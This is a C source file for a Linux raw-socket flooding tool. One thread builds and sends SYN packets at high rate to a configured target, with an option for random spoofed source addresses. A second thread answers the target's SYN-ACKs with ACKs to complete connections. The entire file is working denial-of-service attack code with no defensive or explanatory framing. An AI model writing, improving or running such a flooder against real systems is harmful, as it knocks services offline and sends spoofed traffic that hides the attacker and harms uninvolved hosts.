#define _GNU_SOURCE
#include "thf.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <time.h>
#include <unistd.h>
#include <pthread.h>
#include <sched.h>
#include <linux/if_packet.h>
#include <linux/if_ether.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <sys/random.h>

// Fast checksum calculation using incremental update
static inline uint16_t ip_checksum(void *data, int len) {
    uint32_t sum = 0;
    uint16_t *ptr = data;
    
    while (len > 1) {
        sum += *ptr++;
        len -= 2;
    }
    
    if (len > 0)
        sum += *(uint8_t *)ptr;
    
    while (sum >> 16)
        sum = (sum & 0xffff) + (sum >> 16);
    
    return ~sum;
}

static inline uint16_t tcp_checksum(struct iphdr *iph, struct tcphdr *tcph) {
    uint32_t sum = 0;
    uint16_t tcp_len = ntohs(iph->tot_len) - (iph->ihl << 2);
    
    // Pseudo header
    sum += (iph->saddr >> 16) & 0xFFFF;
    sum += iph->saddr & 0xFFFF;
    sum += (iph->daddr >> 16) & 0xFFFF;
    sum += iph->daddr & 0xFFFF;
    sum += htons(IPPROTO_TCP);
    sum += htons(tcp_len);
    
    // TCP header and data
    uint16_t *ptr = (uint16_t *)tcph;
    int len = tcp_len;
    
    while (len > 1) {
        sum += *ptr++;
        len -= 2;
    }
    
    if (len > 0)
        sum += *(uint8_t *)ptr;
    
    while (sum >> 16)
        sum = (sum & 0xffff) + (sum >> 16);
    
    return ~sum;
}

// RNG state for fast random number generation
typedef struct {
    uint64_t state;
} FastRNG;

static inline void rng_init(FastRNG *rng) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    rng->state = ts.tv_sec * 1000000000ULL + ts.tv_nsec;
}

static inline uint32_t rng_next(FastRNG *rng) {
    // Xorshift64
    rng->state ^= rng->state << 13;
    rng->state ^= rng->state >> 7;
    rng->state ^= rng->state << 17;
    return (uint32_t)(rng->state >> 32);
}

void* syn_sender_thread(void *arg) {
    printf("syn sender is called\n");
    
    RingContext *ctx = (RingContext *)arg;
    Config *conf = ctx->conf;
    PacketRing *ring = &ctx->tx_ring;
    
    // Set CPU affinity to core 0
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(0, &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);
    
    printf("SYN sender thread started on CPU 0\n");
    
    FastRNG rng;
    rng_init(&rng);
    
    uint16_t src_port = 1024;
    uint32_t packets_sent = 0;
    struct timespec start, now, last_print;
    clock_gettime(CLOCK_MONOTONIC, &start);
    last_print = start;
    
    // Rate limiting variables
    uint64_t pps_limit = conf->pps_limit;
    uint64_t ns_per_packet = 0;
    if (pps_limit > 0) {
        ns_per_packet = 1000000000ULL / pps_limit;
    }
    struct timespec next_send = start;
    
    while (ctx->running) {
        // Get next TX frame
        unsigned int frame_idx = ring->frame_num % FRAME_NR;
        unsigned int block_idx = frame_idx / (BLOCK_SIZE / FRAME_SIZE);
        unsigned int block_offset = frame_idx % (BLOCK_SIZE / FRAME_SIZE);
        
        struct tpacket_hdr *hdr = (struct tpacket_hdr *)(
            (uint8_t *)ring->ring + block_idx * BLOCK_SIZE + block_offset * FRAME_SIZE
        );
        
        // Wait for frame to be available
        while (hdr->tp_status != TP_STATUS_AVAILABLE) {
            if (!ctx->running) goto cleanup;
            sched_yield();
        }
        
        // Build packet
        uint8_t *packet = (uint8_t *)hdr + TPACKET_HDRLEN;
        int offset = 0;
        
        // Ethernet header
        struct ethhdr *eth = (struct ethhdr *)packet;
        memcpy(eth->h_dest, conf->dst_mac, 6);
        memcpy(eth->h_source, conf->src_mac, 6);
        eth->h_proto = htons(ETH_P_IP);
        offset += sizeof(struct ethhdr);
        
        // IP header
        struct iphdr *iph = (struct iphdr *)(packet + offset);
        memset(iph, 0, sizeof(struct iphdr));
        iph->ihl = 5;
        iph->version = 4;
        iph->tos = 0;
        iph->tot_len = htons(sizeof(struct iphdr) + sizeof(struct tcphdr));
        iph->id = htons(rng_next(&rng) & 0xFFFF);
        iph->frag_off = 0;
        iph->ttl = conf->ttl;
        iph->protocol = IPPROTO_TCP;
        
        // Source IP: random or fixed
        if (conf->rand_source) {
            iph->saddr = htonl(rng_next(&rng));
        } else {
            iph->saddr = htonl(conf->src_ip_int);
        }
        iph->daddr = htonl(conf->dst_ip_int);
        iph->check = 0;
        iph->check = ip_checksum(iph, sizeof(struct iphdr));
        offset += sizeof(struct iphdr);
        
        // TCP header
        struct tcphdr *tcph = (struct tcphdr *)(packet + offset);
        memset(tcph, 0, sizeof(struct tcphdr));
        
        // Increment source port (full range 1024-65535)
        tcph->source = htons(src_port);
        src_port++;
        if (src_port == 0) src_port = 1024;
        
        tcph->dest = htons(conf->dst_port);
        tcph->seq = htonl(rng_next(&rng));
        tcph->ack_seq = 0;
        tcph->doff = 5;
        tcph->syn = 1;
        tcph->window = htons(65535);
        tcph->check = 0;
        tcph->urg_ptr = 0;
        
        tcph->check = tcp_checksum(iph, tcph);
        offset += sizeof(struct tcphdr);
        
        // Set frame length and status
        hdr->tp_len = offset;
        hdr->tp_status = TP_STATUS_SEND_REQUEST;
        
        // Advance to next frame
        ring->frame_num++;
        packets_sent++;
        
        bool flush = ((packets_sent % 64) == 0);
        
        // Rate limiting
        if (ns_per_packet > 0) {
            clock_gettime(CLOCK_MONOTONIC, &now);
            
            // Calculate next send time
            next_send.tv_nsec += ns_per_packet;
            if (next_send.tv_nsec >= 1000000000ULL) {
                next_send.tv_sec++;
                next_send.tv_nsec -= 1000000000ULL;
            }
            
            // Sleep if we're ahead
            if (now.tv_sec < next_send.tv_sec ||
                (now.tv_sec == next_send.tv_sec && now.tv_nsec < next_send.tv_nsec)) {
                struct timespec sleep_time = {
                    .tv_sec = next_send.tv_sec - now.tv_sec,
                    .tv_nsec = next_send.tv_nsec - now.tv_nsec
                };
                if (sleep_time.tv_nsec < 0) {
                    sleep_time.tv_sec--;
                    sleep_time.tv_nsec += 1000000000ULL;
                }
                // Always flush before sleeping to ensure packets go out immediately
                if (send(ring->fd, NULL, 0, MSG_DONTWAIT) < 0) {
                    // Ignore errors for speed
                    printf("ERRORRRRRR!!!!!\n");
                }
                flush = false;
                nanosleep(&sleep_time, NULL);
            }
        }
        
        if (flush) {
            if (send(ring->fd, NULL, 0, MSG_DONTWAIT) < 0) {
                // Ignore errors for speed
            }
        }
        
        // Print stats every second
        clock_gettime(CLOCK_MONOTONIC, &now);
        if (now.tv_sec > last_print.tv_sec) {
            uint64_t elapsed_ns = (now.tv_sec - last_print.tv_sec) * 1000000000ULL +
                                 (now.tv_nsec - last_print.tv_nsec);
            uint64_t pps = (uint64_t)packets_sent * 1000000000ULL / elapsed_ns;
            printf("\r[SYN Sender] PPS: %lu, Total: %u", pps, packets_sent);
            fflush(stdout);
            last_print = now;
            packets_sent = 0;
        }
    }
    
cleanup:
    // Flush any remaining packets
    if (send(ring->fd, NULL, 0, MSG_DONTWAIT) < 0) {
        perror("Final send failed");
    }

    printf("\nSYN sender thread stopped\n");
    return NULL;
}

void* ack_responder_thread(void *arg) {
    RingContext *ctx = (RingContext *)arg;
    Config *conf = ctx->conf;
    PacketRing *rx_ring = &ctx->rx_ring;
    PacketRing *tx_ring = &ctx->tx_ring;
    
    // Set CPU affinity to core 1
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(1, &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);
    
    printf("ACK responder thread started on CPU 1\n");
    
    uint32_t rx_frame_num = 0;
    uint32_t tx_frame_num = FRAME_NR / 2; // Start from middle of TX ring to avoid collision
    
    while (ctx->running) {
        // Get next RX frame
        unsigned int rx_idx = rx_frame_num % FRAME_NR;
        unsigned int rx_block = rx_idx / (BLOCK_SIZE / FRAME_SIZE);
        unsigned int rx_offset = rx_idx % (BLOCK_SIZE / FRAME_SIZE);
        
        struct tpacket_hdr *rx_hdr = (struct tpacket_hdr *)(
            (uint8_t *)rx_ring->ring + rx_block * BLOCK_SIZE + rx_offset * FRAME_SIZE
        );
        
        // Check if frame is ready
        if (!(rx_hdr->tp_status & TP_STATUS_USER)) {
            sched_yield();
            continue;
        }
        
        uint8_t *rx_packet = (uint8_t *)rx_hdr + TPACKET_HDRLEN;
        
        // Parse received packet
        struct ethhdr *rx_eth = (struct ethhdr *)rx_packet;
        if (ntohs(rx_eth->h_proto) != ETH_P_IP) {
            rx_hdr->tp_status = TP_STATUS_KERNEL;
            rx_frame_num++;
            continue;
        }
        
        struct iphdr *rx_iph = (struct iphdr *)(rx_packet + sizeof(struct ethhdr));
        if (rx_iph->protocol != IPPROTO_TCP) {
            rx_hdr->tp_status = TP_STATUS_KERNEL;
            rx_frame_num++;
            continue;
        }
        
        struct tcphdr *rx_tcph = (struct tcphdr *)(rx_packet + sizeof(struct ethhdr) + 
                                                    (rx_iph->ihl << 2));
        
        // Check if it's a SYN-ACK from our target
        if (rx_tcph->syn && rx_tcph->ack && 
            ntohl(rx_iph->saddr) == conf->dst_ip_int) {
            
            // Get TX frame for ACK response
            unsigned int tx_idx = tx_frame_num % FRAME_NR;
            unsigned int tx_block = tx_idx / (BLOCK_SIZE / FRAME_SIZE);
            unsigned int tx_offset = tx_idx % (BLOCK_SIZE / FRAME_SIZE);
            
            struct tpacket_hdr *tx_hdr = (struct tpacket_hdr *)(
                (uint8_t *)tx_ring->ring + tx_block * BLOCK_SIZE + tx_offset * FRAME_SIZE
            );
            
            // Wait for TX frame to be available
            int retry = 0;
            while (tx_hdr->tp_status != TP_STATUS_AVAILABLE && retry++ < 100) {
                sched_yield();
            }
            
            if (tx_hdr->tp_status != TP_STATUS_AVAILABLE) {
                // Skip this one if TX buffer is full
                rx_hdr->tp_status = TP_STATUS_KERNEL;
                rx_frame_num++;
                continue;
            }
            
            uint8_t *tx_packet = (uint8_t *)tx_hdr + TPACKET_HDRLEN;
            
            // Build ACK packet by swapping
            struct ethhdr *tx_eth = (struct ethhdr *)tx_packet;
            memcpy(tx_eth->h_dest, rx_eth->h_source, 6);
            memcpy(tx_eth->h_source, rx_eth->h_dest, 6);
            tx_eth->h_proto = htons(ETH_P_IP);
            
            struct iphdr *tx_iph = (struct iphdr *)(tx_packet + sizeof(struct ethhdr));
            memcpy(tx_iph, rx_iph, sizeof(struct iphdr));
            tx_iph->saddr = rx_iph->daddr;
            tx_iph->daddr = rx_iph->saddr;
            tx_iph->ttl = conf->ttl;
            tx_iph->check = 0;
            tx_iph->check = ip_checksum(tx_iph, sizeof(struct iphdr));
            
            struct tcphdr *tx_tcph = (struct tcphdr *)(tx_packet + sizeof(struct ethhdr) + 
                                                        sizeof(struct iphdr));
            memset(tx_tcph, 0, sizeof(struct tcphdr));
            tx_tcph->source = rx_tcph->dest;
            tx_tcph->dest = rx_tcph->source;
            tx_tcph->seq = rx_tcph->ack_seq;
            tx_tcph->ack_seq = htonl(ntohl(rx_tcph->seq) + 1);
            tx_tcph->doff = 5;
            tx_tcph->ack = 1;
            tx_tcph->window = htons(65535);
            tx_tcph->check = 0;
            tx_tcph->check = tcp_checksum(tx_iph, tx_tcph);
            
            int pkt_len = sizeof(struct ethhdr) + sizeof(struct iphdr) + sizeof(struct tcphdr);
            tx_hdr->tp_len = pkt_len;
            tx_hdr->tp_status = TP_STATUS_SEND_REQUEST;
            
            tx_frame_num++;
            
            // Send immediately


            send(tx_ring->fd, NULL, 0, MSG_DONTWAIT);
        }
        
        // Release RX frame back to kernel
        rx_hdr->tp_status = TP_STATUS_KERNEL;
        rx_frame_num++;
    }
    
    printf("\nACK responder thread stopped\n");
    return NULL;
}